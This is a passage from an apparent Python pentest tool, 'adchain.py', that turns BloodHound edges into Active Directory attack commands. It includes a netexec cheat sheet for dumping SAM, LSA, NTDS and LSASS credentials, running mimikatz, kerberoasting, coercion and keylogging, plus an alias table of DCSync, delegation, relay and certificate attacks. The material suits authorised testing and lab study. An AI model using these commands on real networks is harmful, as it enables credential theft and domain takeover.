                print(f"    {CYAN(line)}")
            elif line and not line.startswith('  '):
                print(f"    {line}")
            else:
                print(f"    {GREY(line)}" if line.strip().startswith('#') else f"    {line}")

    notes = attack.get('notes', [])
    if notes:
        print()
        print(BOLD("  NOTES / GOTCHAS:"))
        for line in notes:
            print(f"    ! {safe_fmt(line, ctx)}")
    print()


# ======================================================================
#  LIST VIEW
# ======================================================================

NXC_REFERENCE = """
================================================================================
  nxc (netexec) REFERENCE  — all protocols + modules current as of 2026-10
================================================================================

AUTH FLAG RECAP (works across protocols):
  -u <user>           username
  -p '<pass>'         password (always single-quote in zsh)
  -H <nthash>         NTLM Pass-the-Hash (-H :NTHASH also works)
  -k --use-kcache     Kerberos auth via $KRB5CCNAME
  --local-auth        SAM/local admin (not domain)
  --continue-on-success    don't stop at first fail (useful for spray)
  --dns-server <ip>   force DNS (when target isn't resolvable via tun0 DNS)

================================================================================
  SETUP FIRST — fix name resolution over VPN (stops certipy/impacket DNS timeouts)
================================================================================
  # Symptom: 'DNS operation timed out' / 'socket connection error' from certipy,
  # impacket -k, bloodhound-python. Cause: the DC's DNS over tun0 is flaky/UDP-lost.
  # Fix once, then every Kerberos/cert tool stops timing out:

  # 1) Let nxc write the /etc/hosts lines for you from the DC's SMB banner:
  nxc smb <DC_IP> -u 'guest' -p '' --generate-hosts-file dc-hosts
  cat dc-hosts | sudo tee -a /etc/hosts
  #    (or add manually:  <DC_IP>  DC01.<domain> <domain> DC01 )

  # 2) Let nxc write a matching /etc/krb5.conf (needed for -k / PKINIT):
  nxc smb DC01.<domain> -u 'guest' -p '' --generate-krb5-file /etc/krb5.conf

  # 3) For a one-off call without touching files, pass the nameserver inline:
  certipy-ad ... -ns <DC_IP> -dns-tcp        # -dns-tcp survives UDP loss on VPN
  bloodhound-python ... -ns <DC_IP>
  # time must be within 5 min of the DC for Kerberos (fixes "Clock skew too great"):
  sudo ntpdate <DC_IP>          # or: sudo rdate -n <DC_IP>   (either syncs to the DC)

================================================================================
  PROTOCOL: smb      (port 445)
================================================================================
  nxc smb <subnet>/24 -u <user> -p '<pass>'                     # auth check + admin flag
  nxc smb <host>      -u <user> -p '<pass>' --shares             # list shares + perms
  nxc smb <host>      -u <user> -p '<pass>' --sessions           # logged-on users
  nxc smb <host>      -u <user> -p '<pass>' --loggedon-users
  nxc smb <host>      -u <user> -p '<pass>' --users              # domain users (via DC)
  nxc smb <DC_IP>     -u <user> -p '<pass>' --rid-brute          # enumerate users/groups by RID (works w/ guest sometimes)
  nxc smb <DC_IP>     -u 'guest' -p '' --rid-brute               # anonymous RID cycling
  nxc smb <host>      -u <user> -p '<pass>' --groups
  nxc smb <host>      -u <user> -p '<pass>' --pass-pol
  nxc smb <host>      -u <user> -p '<pass>' --sam                # dump SAM (local admin)
  nxc smb <host>      -u <user> -p '<pass>' --lsa                # dump LSA secrets
  nxc smb <host>      -u <user> -p '<pass>' --ntds               # dump NTDS (DC + DA)
  nxc smb <host>      -u <user> -p '<pass>' -x 'whoami /all'     # exec via smbexec
  nxc smb <host>      -u <user> -p '<pass>' -X 'whoami'          # exec via PowerShell
  nxc smb <host>      -u <user> -p '<pass>' --spider <share> --pattern -i password cpassword

  nxc smb modules worth running:
    -M gpp_password        # GPP cpassword cradle (CVE-2014-1812)
    -M gpp_autologin       # GPP autologin creds
    -M spider_plus         # recursive spider for sensitive extensions
    -M nanodump            # dump LSASS via nanodump (admin required)
    -M lsassy              # dump LSASS via lsassy (admin required)
    -M mimikatz            # run mimikatz on remote (admin required)
    -M petitpotam          # trigger PetitPotam coercion
    -M printnightmare      # PrintNightmare check
    -M coerce_plus         # universal coercion module

================================================================================
  PROTOCOL: ldap     (port 389 / 636 for LDAPS)
================================================================================
  nxc ldap <DC_IP> -u <user> -p '<pass>'                        # auth check
  nxc ldap <DC_IP> -u <user> -p '<pass>' --users
  nxc ldap <DC_IP> -u <user> -p '<pass>' --groups
  nxc ldap <DC_IP> -u <user> -p '<pass>' --asreproast /tmp/asrep.hash
  nxc ldap <DC_IP> -u <user> -p '<pass>' --kerberoasting /tmp/krb5tgs.hash
  nxc ldap <DC_IP> -u <user> -p '<pass>' --admin-count          # list adminCount=1
  nxc ldap <DC_IP> -u <user> -p '<pass>' --trusted-for-delegation
  nxc ldap <DC_IP> -u <user> -p '<pass>' --password-not-required
  nxc ldap <DC_IP> -u <user> -p '<pass>' --dnsdump              # DNS zone dump

  nxc ldap modules worth running:
    -M laps                # read ms-Mcs-AdmPwd / msLAPS-Password
    -M maq                 # MachineAccountQuota (default 10)
    -M get-desc-users      # creds hidden in user description field
    -M get-userPassword    # legacy userPassword attribute (rare but critical)
    -M get-unixUserPassword
    -M user-desc           # list user descriptions
    --dc-list              # all DCs + trust info (replaces '-M enum_trusts', removed in nxc 2026)
    -M adcs                # ADCS presence check (ESC8 setup)
    -M group-mem           # group membership
    -M whoami              # confirm identity + token
    -M daclread -o TARGET=<obj> ACTION=read     # read DACL (ACTION=backup to dump)
    -M daclread -o TARGET=<obj> PRINCIPAL=<who> RIGHTS=DCSync   # filter by right
    -M add-computer        # add computer account (uses MAQ)
    -M add-spn             # set SPN on target (requires write)
    -M change-password     # change user password (requires GenericAll)
    -M timeroast           # NTP-based computer account hash (unauth-ish)

================================================================================
  PROTOCOL: winrm    (port 5985 / 5986)
================================================================================
  nxc winrm <subnet>/24 -u <user> -p '<pass>'                   # auth + Pwn3d? check
  nxc winrm <host>      -u <user> -p '<pass>' -x 'whoami'       # exec via WinRM
  # if Pwn3d! → use evil-winrm for interactive shell:
  evil-winrm -i <host> -u <user> -p '<pass>'
  evil-winrm -i <host> -u <user> -H <nthash>

================================================================================
  PROTOCOL: mssql    (port 1433)
================================================================================
  nxc mssql <subnet>/24 -u <user> -p '<pass>'                   # (Pwn3d!) = sysadmin
  nxc mssql <host>      -u <user> -p '<pass>' -x 'whoami'       # xp_cmdshell exec
  nxc mssql <host>      -u <user> -p '<pass>' -q 'SELECT @@version'
  nxc mssql <host>      -u sa -p '<pass>' --local-auth          # SQL auth (not domain)

  mssql modules:
    -M mssql_priv          # check for IMPERSONATE / linked server abuse
    -M nanodump            # dump LSASS from the MSSQL host
    -M mssql_coerce        # coerce auth via xp_dirtree

================================================================================
  PROTOCOL: rdp      (port 3389)
================================================================================
  nxc rdp <subnet>/24 -u <user> -p '<pass>'                     # auth check only
  # for shell:
  xfreerdp /u:<user> /p:'<pass>' /v:<host> /dynamic-resolution
  xfreerdp /u:<user> /pth:<nthash> /v:<host>  # needs RestrictedAdmin on target

================================================================================
  PROTOCOL: ssh      (port 22)
================================================================================
  nxc ssh <subnet>/24 -u <user> -p '<pass>'
  nxc ssh <host>      -u <user> --key-file <id_rsa>
  nxc ssh modules:
    -M checkroot          # test sudo -l + root marker
    -M logkeys            # log keystrokes (post-auth)

================================================================================
  PROTOCOL: ftp / vnc / nfs    (less common)
================================================================================
  nxc ftp <host> -u <user> -p '<pass>'
  nxc vnc <host> -p '<pass>'              # VNC = pass only
  nxc nfs <host>                           # list exports, no auth usually

================================================================================
  GENERIC OUTPUT MARKERS (what to look for across protocols)
================================================================================
  [*]                     informational
  [+]                     valid credentials (NOT admin yet)
  [+] (Pwn3d!)            local admin on this host → shell/dump works
  STATUS_LOGON_FAILURE    wrong creds OR local-only → try --local-auth
  STATUS_ACCOUNT_RESTRICTION    time restriction / disabled / smartcard-only
  STATUS_PASSWORD_EXPIRED        creds valid but expired → change via nxc smb -M change-password
  STATUS_ACCOUNT_LOCKED_OUT      stop spraying, trigger lockout policy

================================================================================
  CONFIG FILES (what nxc reads at startup)
================================================================================
  ~/.nxc/nxc.conf         # default config (edit for BH-CE mode)
  ~/.nxc/logs/            # per-run logs
  ~/.nxc/screenshots/     # if --screenshot flag ever used
  ~/.nxc/workspace.db     # SQLite with history (optional)

================================================================================
"""


def list_attacks():
    banner()
    print(BOLD(f"Available attacks ({len(ATTACKS)} total, grouped by category):\n"))
    by_cat = {}
    for name, atk in ATTACKS.items():
        by_cat.setdefault(atk['category'], []).append((name, atk))
    for cat in sorted(by_cat.keys()):
        print(BOLD(f"  [{cat}]"))
        for name, atk in by_cat[cat]:
            desc = atk['description'][:72]
            print(f"    {name:<28s} {sev_tag(atk['severity'])}  {desc}")
        print()
    print(GREY("Usage:"))
    print(GREY("  adchain.py lookup <attack> -s <you> -t <target> --target-type <Type> -d <domain> --dc-ip <ip> -p '<pass>'"))
    print(GREY("  adchain.py lookup <attack> --explain      # just description + inputs guide"))
    print()


# ======================================================================
#  ATTACK NAME ALIASES (v4.3.11)
#  BloodHound/common edge names -> canonical tool attack names. Keys are
#  lowercase; resolution in main() lowercases the user's input before lookup.
#  Lets `lookup getchangesall` hit DCSync, `lookup rbcd` hit AllowedToAct, etc.
# ======================================================================
ATTACK_ALIASES = {
    # DCSync / replication edges
    'getchanges'            : 'DCSync',
    'getchangesall'         : 'DCSync',
    'getchangesinfilteredset': 'DCSync',
    'dcsync'                : 'DCSync',
    'syncchanges'           : 'DCSync',
    # RBCD (resource-based constrained delegation)
    'rbcd'                  : 'AllowedToAct',
    'allowedtoact'          : 'AllowedToAct',
    'addallowedtoact'       : 'AllowedToAct',
    'writeaccountrestrictions_rbcd': 'AllowedToAct',
    # constrained delegation
    'allowedtodelegate'     : 'AllowedToDelegate',
    'addallowedtodelegate'  : 'AllowedToDelegate',
    # unconstrained delegation
    'unconstraineddelegation': 'UnconstrainedDelegation',
    'allowedtodelegatetoanything': 'UnconstrainedDelegation',
    # ACL edges
    'genericall'            : 'GenericAll',
    'allextendedrights'     : 'AllExtendedRights',
    'genericwrite'          : 'GenericWrite',
    'writedacl'             : 'WriteDacl',
    'writeowner'            : 'WriteOwner',
    'owns'                  : 'Owns',
    'ownsobject'            : 'Owns',
    'writespn'              : 'WriteSPN',
    'addspn'                : 'WriteSPN',
    'forcechangepassword'   : 'ForceChangePassword',
    'writeaccountrestrictions': 'WriteAccountRestrictions',
    # shadow credentials / key credential link
    'addkeycredentiallink'  : 'AddKeyCredentialLink',
    'writekeycredentiallink': 'AddKeyCredentialLink',
    'shadowcred'            : 'ShadowCredentials',
    'shadowcreds'           : 'ShadowCredentials',
    'shadowcredentials'     : 'ShadowCredentials',
    # group membership
    'addmember'             : 'AddMember',
    'addmembers'            : 'AddMember',
    'addself'               : 'AddSelf',
    # GPO / OU
    'writegplink'           : 'WriteGPLink',
    'addgplink'             : 'WriteGPLink',
    # LAPS / gMSA
    'readlapspassword'      : 'ReadLAPSPassword',
    'synclapspassword'      : 'ReadLAPSPassword',
    'readgmsapassword'      : 'ReadGMSAPassword',
    'readgmsa'              : 'ReadGMSAPassword',
    'dumpsmsapassword'      : 'ReadGMSAPassword',
    # roasting
    'kerberoast'            : 'Kerberoast',
    'kerberoasting'        : 'Kerberoast',
    'asreproast'            : 'ASREPRoast',
    'asreproastable'        : 'ASREPRoast',
    # trusts
    'sameforesttrust'       : 'SameForestTrust',
    'parentchild'           : 'SameForestTrust',
    'parentchildtrust'      : 'SameForestTrust',
    'trustkey'              : 'TrustKey',
    'abusetgtdelegation'    : 'TrustKey',
    'crossforesttrust'      : 'ForestTrust',
    'foresttrust'           : 'ForestTrust',
    'sidhistory'            : 'SIDHistory',
    # coercion
    'coerceandrelaygpoabuse': 'Coercer',
    'coerce'                : 'Coercer',
    # dMSA
    'badsuccessor'          : 'BadSuccessor',
    'dmsa'                  : 'BadSuccessor',
    # v4.4.0 - lateral movement edges
    'adminto'               : 'AdminTo',
    'localadmin'            : 'AdminTo',
    'canrdp'                : 'CanRDP',
    'rdp'                   : 'CanRDP',
    'canpsremote'           : 'CanPSRemote',
    'psremote'              : 'CanPSRemote',
    'winrm'                 : 'CanPSRemote',
    'executedcom'           : 'ExecuteDCOM',
    'dcom'                  : 'ExecuteDCOM',
    # v4.4.0 - AD CS extras
    'goldencert'            : 'GoldenCert',
    'goldencertificate'     : 'GoldenCert',
    'forgecert'             : 'GoldenCert',
    'manageca'              : 'ESC7',
    'managecertificates'    : 'ESC7',
    'writealtsecurityidentities': 'ESC14',
    'esc6a'                 : 'ESC6',
    'esc6b'                 : 'ESC6',
    'esc9a'                 : 'ESC9',
    'esc9b'                 : 'ESC9',
    'esc10a'                : 'ESC10',
    'esc10b'                : 'ESC10',
    # v4.4.0 - trust/SID extras
    'spoofsidhistory'       : 'SIDHistory',
    'hastrustkeys'          : 'TrustKey',
    # v4.4.0 - limited/raw ownership variants (map to same attacks)
    'writeownerlimitedrights': 'WriteOwner',
    'writeownerraw'         : 'WriteOwner',
    'ownslimitedrights'     : 'Owns',
    'ownsraw'               : 'Owns',
    # v4.4.0 - MSSQL canonical BH name
    'sqladmin'              : 'MSSQL',
    'sqlexec'               : 'MSSQL',
    # v4.4.0 - coercion relay variants
    'coerceandrelayntlmtosmb' : 'NTLMRelay',
    'coerceandrelayntlmtoldap': 'NTLMRelay',
    'coerceandrelayntlmtoldaps': 'NTLMRelay',
    'coerceandrelayntlmtoadcs': 'ESC8',
    'coerceandrelayntlmtoadcsrpc': 'ESC11',
    # v4.4.0 - enrollment
    'enroll'                : 'ESC1',
    'enrollonbehalfof'      : 'ESC3',
    # credential-access / lateral additions
    'gpppassword'    : 'GPPPassword',
    'gpp'            : 'GPPPassword',
    'gpp_password'   : 'GPPPassword',
    'dpapi'          : 'DPAPI',
    'pth'            : 'PassTheHash',
    'passthehash'    : 'PassTheHash',
    'responder'      : 'Responder',
    'llmnr'          : 'Responder',
    'nbns'           : 'Responder',
    'poisoning'      : 'Responder',
    'spray'          : 'PasswordSpray',
    'passwordspray'  : 'PasswordSpray',
    'kerbrute'       : 'PasswordSpray',
    'serveroperators'    : 'ServerOperators',
    'certifried'         : 'Certifried',
    'cve202226923'       : 'Certifried',
    'esc12'              : 'ESC12',
    'esc17'              : 'ESC17',
    'passthecert'        : 'PassTheCert',
    'ntlmv1'             : 'NTLMv1Downgrade',
    'ntlmv1downgrade'    : 'NTLMv1Downgrade',
    'ntlmdowngrade'      : 'NTLMv1Downgrade',
    'precreated'         : 'PreCreatedComputer',
    'precreatedcomputer' : 'PreCreatedComputer',
    'seimpersonate'      : 'SeImpersonate',
    'potato'             : 'SeImpersonate',
    'printspoofer'       : 'SeImpersonate',
    'godpotato'          : 'SeImpersonate',
    'juicypotato'        : 'SeImpersonate',
    'sccm'               : 'SCCM',
    'mecm'               : 'SCCM',
    'wsus'               : 'WSUS',
    'sharpwsus'          : 'WSUS',
}


# ======================================================================
#  MAIN
# ======================================================================

def main():
    ap = argparse.ArgumentParser(
        prog='adchain.py',
        description='AD Attack Chain Runner - BloodHound to shell translator',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=textwrap.dedent("""\
            Examples:
                adchain.py --list
                adchain.py lookup WriteDacl -s braun -t 'DC=sern,DC=local' \\
                    --target-type Domain -d sern.local --dc-ip 10.0.17.4 \\
                    -p 'ILov3CRTBr4unTube!'
                adchain.py lookup AllowedToAct -s svc_backup -t FILESRV01 \\
                    --target-type Computer -d sern.local --dc-ip 10.0.17.4 \\
                    -p 'ibm.2000'
                adchain.py lookup ESC1 --explain
        """))
    ap.add_argument('--list', action='store_true', help='List all attacks and exit')
    sub = ap.add_subparsers(dest='cmd', help='Subcommand')

    sub.add_parser('nxc-ref', help='v4.3: print nxc modules & flags cheatsheet (all protocols)')

    p_look = sub.add_parser('lookup', help='Show commands for an attack')
    p_look.add_argument('attack', help='Attack name')
    p_look.add_argument('--explain', action='store_true', help='Description + inputs only (no commands)')
    p_look.add_argument('-s', '--attacker', help='YOUR username (sAMAccountName you auth with, e.g. DC02$, jackie, administrator). NOT the domain.')
    p_look.add_argument('-t', '--target', help='Target identifier')
    p_look.add_argument('--target-type',
                        choices=['User', 'Computer', 'Group', 'Domain', 'OU', 'GPO',
                                 'CertTemplate', 'CA', 'any'],
                        help='Target type (BloodHound icon)')
    p_look.add_argument('-d', '--domain', help='Domain FQDN')
    p_look.add_argument('--dc-ip', help='DC IP')
    p_look.add_argument('-p', '--password', help='Attacker password')
    p_look.add_argument('-H', '--hash', help='Attacker NT hash')
    p_look.add_argument('--extra', action='append', default=[],
                        help='Extra k=v (repeatable), e.g. --extra template=User --extra ca=SERN-CA')
    p_look.add_argument('--complete', action='store_true',
                        help='v4.3: also print the full POST-HASH end-to-end chain '
                             '(nxc PtH spray, shell options, Kerberos path, DCSync, '
                             'BadSuccessor Server 2025 check, cleanup verify).')
    p_look.add_argument('--no-color', action='store_true',
                        help='Disable ANSI colors (for piping to file / grep).')
    p_look.add_argument('--loot-hash', default=None, metavar='NTHASH',
                        help="v4.3.1: the NT hash you ALREADY extracted from the target "
                             "(substituted into the --complete playbook so it is copy-paste ready).")
    p_look.add_argument('--subnet', default=None, metavar='CIDR',
                        help="v4.3.1: target subnet (e.g. 10.0.0.0/24) substituted into the PtH-spray steps.")
    p_look.add_argument('--host', default=None, metavar='HOST',
                        help="v4.3.1: a specific host/IP substituted into the shell / Kerberos steps.")

    args = ap.parse_args()

    if args.list:
        list_attacks()
        return

    if args.cmd == 'nxc-ref':
        banner()
        print(NXC_REFERENCE)
        return

    if args.cmd != 'lookup':
        banner()
        ap.print_help()
        sys.exit(0)

    # v4.3.11 - resolve BloodHound edge-name aliases (case-insensitive) before the
    # "Unknown attack" error, so e.g. `lookup getchangesall` -> DCSync, `rbcd` -> AllowedToAct.
    if args.attack not in ATTACKS:
        canon = ATTACK_ALIASES.get(args.attack.lower())
        if not canon:
            # also accept a canonical name typed in any case (e.g. `dcsync` -> DCSync)
            for n in ATTACKS:
                if n.lower() == args.attack.lower():
                    canon = n
                    break
        if canon:
            print(GREY(f"[i] '{args.attack}' resolved to attack '{canon}' (alias)."))
            args.attack = canon

    if args.attack not in ATTACKS:
        print(RED(f"[!] Unknown attack: {args.attack}"))
        close = [n for n in ATTACKS if args.attack.lower() in n.lower()]
        if close:
            print(f"    Did you mean: {', '.join(close)}?")
        print(f"    Use --list for all available.")
        sys.exit(1)

    attack = ATTACKS[args.attack]
    banner()

    if args.explain:
        # explain mode: no real target, so fill readable placeholders for any
        # {token} that appears in where_to_find / notes prose.
        ctx = {'target_type': args.target_type or 'any',
               'attacker': '<you>', 'target': '<target>', 't_sam': '<target>',
               't_sam_clean': '<target>', 't_dn': '<target-dn>', 't_id': '<target>',
               'target_fqdn': '<target.fqdn>', 'dc_fqdn': '<dc.fqdn>',
               'domain': '<domain>', 'domain_upper': '<DOMAIN>', 'dc_ip': '<dc-ip>',
               'password': '<pass>', 'hash': '<nt-hash>', 'template': '<template>',
               'ca': '<CA>', 'gpo_id': '<GPO>', 'gpo_guid': '<GPO_GUID>',
               't_dn_domain': '<DC=domain>', 'ou_dn': '<OU>', 'dmsa_name': '<dMSA$>',
               'loot_hash': None, 'subnet': None, 'host': None}
        print_attack(args.attack, attack, ctx, explain_only=True)
        return

    required = ('attacker', 'target', 'target_type', 'domain', 'dc_ip')
    missing = [r for r in required if not getattr(args, r.replace('_dc', 'dc'), None)]
    if not (args.attacker and args.target and args.target_type and args.domain and args.dc_ip):
        print(RED("[!] Missing required args for command rendering."))
        print(GREY("    Required: -s <attacker> -t <target> --target-type <type> -d <domain> --dc-ip <ip>"))
        print(GREY("    OR use --explain for description + inputs guide only."))
        sys.exit(1)

    # v4.4.2 — Validate attacker (-s) first
    att_warnings = validate_attacker(args.attacker, args.domain)
    for w in att_warnings:
        print(w)
    if att_warnings:
        print()

    # Validate target vs type
    warnings = validate_target(args.target, args.target_type)
    for w in warnings:
        print(w)
    if warnings:
        print()

    # Parse extras
    extra = {}
    for kv in args.extra:
        if '=' in kv:
            k, v = kv.split('=', 1)
            extra[k.replace('-', '_')] = v

    # Build context
    tt = args.target_type
    t_sam  = target_sam(args.target, tt)
    t_dn   = target_dn(args.target, tt, args.domain)
    t_fqdn = target_fqdn(args.target, tt, args.domain)

    ctx = {
        'attacker'      : args.attacker,
        'target'        : args.target,
        'target_type'   : tt,
        't_sam'         : t_sam,
        't_dn'          : t_dn,
        't_id'          : (t_dn if tt in ('Domain', 'OU', 'GPO', 'CertTemplate', 'CA') else t_sam),
        't_sam_clean'   : args.target.rstrip('$'),
        'target_fqdn'   : t_fqdn,
        'dc_fqdn'       : 'dc01.' + args.domain,
        'domain'        : args.domain,
        'domain_upper'  : args.domain.upper(),
        'dc_ip'         : args.dc_ip,
        'password'      : args.password or '<PASSWORD>',
        'hash'          : args.hash or '<NT_HASH>',
        # defaults for --extra placeholders
        'template'      : '<TEMPLATE>',
        'ca'            : '<CA>',
        'gpo_id'        : '<GPO_GUID>',
        # v4.3.8 — GPO GUID (from DN or bare target) + domain DN part for -target-dn
        'gpo_guid'      : gpo_guid_from_dn(args.target) or args.target.strip('{}'),
        't_dn_domain'   : dc_from_domain(args.domain),
        # v4.3 — BadSuccessor placeholders
        'ou_dn'         : '<OU_DN_WITH_CREATECHILD>',
        'dmsa_name'     : 'HPIVOT_DMSA$',
        # v4.3.1 — paste-ready playbook substitutions (optional)
        'loot_hash'     : args.loot_hash,
        'subnet'        : args.subnet,
        'host'          : args.host,
    }
    ctx.update(extra)

    # v4.4.1 — trust attack context: derive parent tokens from --extra
    if extra.get('parent_domain'):
        pd = extra['parent_domain']
        ctx['parent_domain'] = pd
        ctx['parent_domain_upper'] = pd.upper()
        ctx['parent_netbios'] = pd.split('.')[0].upper()
        ctx['parent_dn'] = dc_from_domain(pd)
    else:
        ctx.setdefault('parent_domain', '<PARENT_DOMAIN>')
        ctx.setdefault('parent_domain_upper', '<PARENT_DOMAIN>')
        ctx.setdefault('parent_netbios', '<PARENT_NETBIOS>')
        ctx.setdefault('parent_dn', '<DC=PARENT>')

    if extra.get('parent_dc_ip'):
        ctx['parent_dc_ip'] = extra['parent_dc_ip']
    else:
        ctx.setdefault('parent_dc_ip', '<PARENT_DC_IP>')

    if extra.get('parent_dc_fqdn'):
        ctx['parent_dc_fqdn'] = extra['parent_dc_fqdn']
    elif extra.get('parent_domain') and extra.get('parent_dc_name'):
        ctx['parent_dc_fqdn'] = extra['parent_dc_name'] + '.' + extra['parent_domain']
    elif extra.get('parent_domain'):
        ctx.setdefault('parent_dc_fqdn', 'DC01.' + extra['parent_domain'])
    else:
        ctx.setdefault('parent_dc_fqdn', '<PARENT_DC_FQDN>')

    if extra.get('parent_sid'):
        ctx['parent_sid'] = extra['parent_sid']
    else:
        ctx.setdefault('parent_sid', '<PARENT_SID>')

    if extra.get('child_sid'):
        ctx['child_sid'] = extra['child_sid']
    else:
        # child_sid = try to build from domain SID if not given
        ctx.setdefault('child_sid', '<CHILD_SID>')

    if extra.get('trust_key_aes'):
        ctx['trust_key_aes'] = extra['trust_key_aes']
    else:
        ctx.setdefault('trust_key_aes', '<TRUST_KEY_AES>')

    if extra.get('trust_key_rc4'):
        ctx['trust_key_rc4'] = extra['trust_key_rc4']
    else:
        ctx.setdefault('trust_key_rc4', '<TRUST_KEY_RC4>')

    if extra.get('child_krbtgt'):
        ctx['child_krbtgt'] = extra['child_krbtgt']
    else:
        ctx.setdefault('child_krbtgt', '<CHILD_KRBTGT_NT>')

    print_attack(args.attack, attack, ctx)

    # v4.3: if --complete, append the POST-HASH playbook with substituted values.
    # This gives the operator every follow-up step inline (nxc spray, shell,
    # Kerberos path, DCSync, BadSuccessor) without having to chain lookups.
    if args.complete:
        playbook = render_post_hash_playbook(ctx)
        # Light coloring of section headers (lines starting with "  STEP N")
        for line in playbook.split('\n'):
            if line.startswith('================') or line.startswith('  COMPLETE PATH'):
                print(BLUE(line))
            elif line.startswith('────────'):
                print(GREY(line))
            elif line.strip().startswith('STEP ') and ' - ' in line:
                print(CYAN(line))
            elif line.strip().startswith('#'):
                print(GREY(line))
            elif ' (Pwn3d!)' in line or 'JACKPOT' in line:
                print(GREEN(line))
            elif 'STATUS_LOGON_FAILURE' in line or '[!]' in line:
                print(RED(line))
            else:
                print(line)


if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        print('\n[!] interrupted')
        sys.exit(130)
